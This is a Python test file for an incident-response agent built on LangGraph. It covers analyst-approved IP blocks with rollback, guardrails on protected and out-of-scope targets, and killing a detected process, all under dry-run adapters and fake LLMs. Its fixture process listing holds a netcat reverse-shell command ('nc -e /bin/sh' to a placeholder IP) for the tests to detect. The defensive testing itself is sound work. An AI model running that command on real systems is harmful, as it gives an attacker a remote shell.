"""Unit and integration tests for the LangGraph Response / Action Agent."""

from __future__ import annotations

import asyncio
from pathlib import Path
from typing import Any

from app.modules.agents.response import PlannedToolCall, ResponseAgent
from app.modules.agents.response.planner import (
    ReActStepDecision,
    TelemetryTriageDraft,
)
from app.modules.approvals.repository import InMemoryActionExecutionRepository
from app.modules.approvals.service import ApprovalService
from app.modules.correlation.repositories.mock_repository import MockFindingsRepository
from app.modules.correlation.schemas.incidents import IncidentRecord
from app.modules.correlation.schemas.recommendations import RecommendedAction
from app.modules.tool_management import DryRunExecutionAdapter


class _FakeStructuredLLM:
    def __init__(self) -> None:
        self._schema: Any = None
        self._calls = 0

    def with_structured_output(self, schema: Any) -> "_FakeStructuredLLM":
        self._schema = schema
        return self

    async def ainvoke(self, prompt: Any) -> Any:
        self._calls += 1
        if self._schema is TelemetryTriageDraft:
            return TelemetryTriageDraft(
                findings_summary="Detected suspicious netcat reverse shell on PID 4321 under www-data.",
                suggested_follow_up="kill_process(pid=4321)",
            )
        if self._calls == 1:
            return ReActStepDecision(
                done=False,
                summary="Blocking SSH port from attacker IP",
                next_step=PlannedToolCall(
                    tool_name="manage_firewall_rule",
                    arguments={
                        "action": "deny",
                        "ip": "198.51.100.77",
                        "port": 22,
                        "protocol": "tcp",
                    },
                    rationale="Block SSH brute force port from attacker IP.",
                ),
            )
        return ReActStepDecision(
            done=True,
            summary="Containment completed for 198.51.100.77.",
        )


def _make_incident(action: RecommendedAction) -> IncidentRecord:
    return IncidentRecord(
        incident_id=action.incident_id,
        title="Test Incident",
        status="OPEN",
        severity="HIGH",
        confidence=0.9,
        summary="Test incident for Response Agent.",
        recommended_actions=[action],
    )


def test_response_agent_executes_and_rolls_back_ip_block(tmp_path: Path) -> None:
    repo = MockFindingsRepository(file_path=tmp_path / "store.json")
    action = RecommendedAction(
        action_id="ACT-1",
        incident_id="INC-RESP-1",
        action_type="TEMPORARY_IP_BLOCK",
        name="Block attacker",
        description="Block 185.220.101.42",
        target="185.220.101.42",
        reason="Brute force",
        confidence=0.9,
    )
    asyncio.run(repo.create_incident(_make_incident(action)))

    adapter = DryRunExecutionAdapter()
    agent = ResponseAgent(adapter=adapter)
    service = ApprovalService(
        findings_repository=repo,
        execution_repository=InMemoryActionExecutionRepository(),
        runner=agent,
    )

    updated_action, execution = asyncio.run(
        service.approve_and_execute(
            incident_id="INC-RESP-1",
            action_id="ACT-1",
            decided_by="analyst1",
            decision_reason="Confirmed attack",
            parameters={"ttl_seconds": 1800},
        )
    )
    assert updated_action.approval_status == "EXECUTED"
    assert execution.approval_status == "EXECUTED"
    assert len(execution.tool_calls) == 1
    assert execution.tool_calls[0].verified is True
    assert execution.rollback is not None and execution.rollback.supported is True

    _, rolled_back = asyncio.run(
        service.rollback_action(
            incident_id="INC-RESP-1",
            action_id="ACT-1",
            requested_by="analyst1",
            reason="False positive",
        )
    )
    assert rolled_back.rollback is not None
    assert rolled_back.rollback.rolled_back is True
    assert adapter.executed_commands[-1] == [
        "iptables",
        "-D",
        "INPUT",
        "-s",
        "185.220.101.42",
        "-j",
        "DROP",
    ]


def test_response_agent_blocks_protected_ip_via_guardrails(tmp_path: Path) -> None:
    repo = MockFindingsRepository(file_path=tmp_path / "store.json")
    action = RecommendedAction(
        action_id="ACT-GUARD-1",
        incident_id="INC-RESP-2",
        action_type="TEMPORARY_IP_BLOCK",
        name="Block localhost",
        description="Bad recommendation targeting loopback",
        target="127.0.0.1",
        reason="Noisy log",
        confidence=0.4,
    )
    asyncio.run(repo.create_incident(_make_incident(action)))

    adapter = DryRunExecutionAdapter()
    service = ApprovalService(
        findings_repository=repo,
        execution_repository=InMemoryActionExecutionRepository(),
        runner=ResponseAgent(adapter=adapter),
    )

    updated_action, execution = asyncio.run(
        service.approve_and_execute(
            incident_id="INC-RESP-2",
            action_id="ACT-GUARD-1",
            decided_by="analyst1",
        )
    )
    assert updated_action.approval_status == "FAILED"
    assert execution.error is not None
    assert "protected" in execution.error.lower()
    assert adapter.executed_commands == []


def test_response_agent_containment_review_with_llm_and_fallback() -> None:
    action = RecommendedAction(
        action_id="ACT-LLM-1",
        incident_id="INC-RESP-3",
        action_type="CONTAINMENT_REVIEW",
        name="Contain SSH attacker",
        description="Deny SSH from 198.51.100.77",
        target="198.51.100.77",
        reason="Repeated failed root logins",
        confidence=0.85,
    )
    incident = _make_incident(action)

    # With fake LLM
    adapter_llm = DryRunExecutionAdapter()
    agent_llm = ResponseAgent(adapter=adapter_llm, llm=_FakeStructuredLLM())
    res_llm = asyncio.run(
        agent_llm.execute_action(incident=incident, action=action, parameters={})
    )
    assert res_llm.success is True
    assert res_llm.tool_calls[0].tool_name == "manage_firewall_rule"

    # Without LLM -> heuristic fallback
    adapter_fb = DryRunExecutionAdapter()
    agent_fb = ResponseAgent(adapter=adapter_fb, llm=None)
    res_fb = asyncio.run(
        agent_fb.execute_action(incident=incident, action=action, parameters={})
    )
    assert res_fb.success is True
    assert res_fb.tool_calls[0].tool_name == "block_ip"


def test_response_agent_advisory_action_runs_no_commands() -> None:
    action = RecommendedAction(
        action_id="ACT-DOC-1",
        incident_id="INC-RESP-4",
        action_type="DOCUMENT_AND_CLOSE",
        name="Document incident",
        description="Close benign alert",
        target="web-01",
        reason="Authorized pentest",
        confidence=0.95,
    )
    adapter = DryRunExecutionAdapter()
    agent = ResponseAgent(adapter=adapter)
    res = asyncio.run(
        agent.execute_action(
            incident=_make_incident(action),
            action=action,
            parameters={},
        )
    )
    assert res.success is True
    assert res.tool_calls == []
    assert adapter.executed_commands == []


def test_response_agent_react_discovers_pid_and_kills_process() -> None:
    class _DiscoveryLLM:
        def __init__(self) -> None:
            self.step = 0

        def with_structured_output(self, _schema: Any) -> "_DiscoveryLLM":
            return self

        async def ainvoke(self, prompt: Any) -> ReActStepDecision:
            self.step += 1
            if self.step == 1:
                return ReActStepDecision(
                    done=False,
                    summary="Inspecting processes on web-server",
                    next_step=PlannedToolCall(
                        tool_name="collect_telemetry",
                        arguments={"target": "web-server", "scope": "processes"},
                    ),
                )
            if self.step == 2:
                assert "4321" in str(prompt)
                return ReActStepDecision(
                    done=False,
                    summary="Terminating reverse shell PID 4321",
                    next_step=PlannedToolCall(
                        tool_name="kill_process",
                        arguments={"pid": 4321, "signal": "KILL"},
                    ),
                )
            return ReActStepDecision(
                done=True,
                summary="Observed PID 4321 reverse shell and terminated it.",
            )

    adapter = DryRunExecutionAdapter(
        simulated_stdout={
            "ps aux": "www-data  4321  0.1  0.0  1234  567 ?  S  01:00  0:00 nc -e /bin/sh 198.51.100.77 4444"
        }
    )
    action = RecommendedAction(
        action_id="ACT-KILL-1",
        incident_id="INC-RESP-5",
        action_type="KILL_PROCESS",
        name="Kill reverse shell on web-server",
        description="Find and kill reverse shell running on web-server.",
        target="web-server",
        reason="Command injection spawned reverse shell.",
        confidence=0.92,
    )
    agent = ResponseAgent(adapter=adapter, llm=_DiscoveryLLM())
    res = asyncio.run(
        agent.execute_action(
            incident=_make_incident(action),
            action=action,
            parameters={},
        )
    )
    assert res.success is True
    assert [c.tool_name for c in res.tool_calls] == [
        "collect_telemetry",
        "inspect_process",
        "kill_process",
    ]
    assert "4321" in res.summary


def test_response_agent_new_deterministic_actions_and_telemetry_triage() -> None:
    adapter = DryRunExecutionAdapter(
        simulated_stdout={"ps aux": "www-data 4321 nc -e /bin/sh 198.51.100.77 4444"}
    )
    agent = ResponseAgent(adapter=adapter, llm=_FakeStructuredLLM())

    tel_action = RecommendedAction(
        action_id="ACT-TEL-1",
        incident_id="INC-RESP-6",
        action_type="COLLECT_ADDITIONAL_TELEMETRY",
        name="Collect telemetry",
        description="Inspect web-server processes",
        target="web-server",
        reason="Check for active shell",
        confidence=0.85,
    )
    tel_res = asyncio.run(
        agent.execute_action(
            incident=_make_incident(tel_action),
            action=tel_action,
            parameters={"scope": "processes"},
        )
    )
    assert tel_res.success is True
    assert "Suggested follow-up: kill_process(pid=4321)" in tel_res.summary

    port_action = RecommendedAction(
        action_id="ACT-PORT-1",
        incident_id="INC-RESP-6",
        action_type="BLOCK_PORT",
        name="Block port 4444",
        description="Block C2 port",
        target="198.51.100.77",
        reason="C2 traffic",
        confidence=0.9,
    )
    port_res = asyncio.run(
        agent.execute_action(
            incident=_make_incident(port_action),
            action=port_action,
            parameters={"port": 4444},
        )
    )
    assert port_res.success is True
    assert port_res.tool_calls[0].tool_name == "manage_firewall_rule"

    acct_action = RecommendedAction(
        action_id="ACT-ACC-1",
        incident_id="INC-RESP-6",
        action_type="DISABLE_ACCOUNT",
        name="Disable jdoe",
        description="Lock compromised user",
        target="jdoe",
        reason="Brute force success",
        confidence=0.9,
    )
    acct_res = asyncio.run(
        agent.execute_action(
            incident=_make_incident(acct_action),
            action=acct_action,
            parameters={},
        )
    )
    assert acct_res.success is True
    assert acct_res.tool_calls[0].tool_name == "disable_account"
    assert acct_res.rollback is not None and acct_res.rollback.tool_name == "enable_account"


def test_response_agent_react_blocks_out_of_scope_target() -> None:
    class _OutOfScopeLLM:
        def with_structured_output(self, _schema: Any) -> "_OutOfScopeLLM":
            return self

        async def ainvoke(self, _prompt: Any) -> ReActStepDecision:
            return ReActStepDecision(
                done=False,
                summary="Trying unrelated host",
                next_step=PlannedToolCall(
                    tool_name="collect_telemetry",
                    arguments={"target": "unrelated-db-01", "scope": "processes"},
                ),
            )

    adapter = DryRunExecutionAdapter()
    action = RecommendedAction(
        action_id="ACT-SCOPE-1",
        incident_id="INC-RESP-7",
        action_type="CONTAINMENT_REVIEW",
        name="Contain web-server",
        description="Inspect web-server only",
        target="web-server",
        reason="Scoped to web-server",
        confidence=0.8,
    )
    agent = ResponseAgent(adapter=adapter, llm=_OutOfScopeLLM())
    res = asyncio.run(
        agent.execute_action(
            incident=_make_incident(action),
            action=action,
            parameters={},
        )
    )
    assert res.success is False
    assert res.error is not None and "scope violation" in res.error.lower()
    assert adapter.executed_commands == []
